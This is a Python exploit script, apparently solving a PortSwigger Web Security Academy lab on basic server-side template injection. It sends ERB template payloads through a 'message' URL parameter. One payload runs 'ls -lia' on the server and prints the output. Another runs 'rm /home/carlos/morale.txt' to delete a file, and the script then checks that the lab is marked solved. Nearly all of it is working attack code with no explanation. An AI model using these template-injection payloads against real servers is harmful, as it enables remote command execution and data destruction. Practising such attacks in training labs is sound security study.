# python server_side_template_injection_solution_1.py -t https://0ade00cd0472fe2f8067760400cc005a.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import time
import urllib.parse


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')

        self.domain = self.url.replace('https://', '').replace('http://', '').split('/')[0]
        
        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def send_request_get(self, url, headers=None, follow_redirects=False):
        response = self.session.get(url=url, headers=headers, follow_redirects=follow_redirects)
        return response


def main():
    parser = argparse.ArgumentParser(description="Lab: Basic server-side template injection")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.proxy
    )

    payload = f"{exploit_bot.url}/?message={urllib.parse.quote_plus("<%= `ls -lia` %>", safe='')}"
    res = exploit_bot.send_request_get(
        url=payload,
        follow_redirects=True
    )
    match = re.search(r'(?<=</section>)\s*<div>(.*?)</div>', res.text, re.DOTALL)
    if match:
        command_output = match.group(1).strip()
        print(f"[+] Command output: {command_output}")

    payload = f"{exploit_bot.url}/?message={urllib.parse.quote_plus("<%= `rm /home/carlos/morale.txt` %>", safe='')}"
    res = exploit_bot.send_request_get(
        url=payload,
        follow_redirects=True
    )

    res = exploit_bot.send_request_get(url=f"{exploit_bot.url}/", follow_redirects=True)
    if "Congratulations, you solved the lab!" in res.text:
        print(f"[*] Solved lab!")


if __name__ == "__main__":
    main()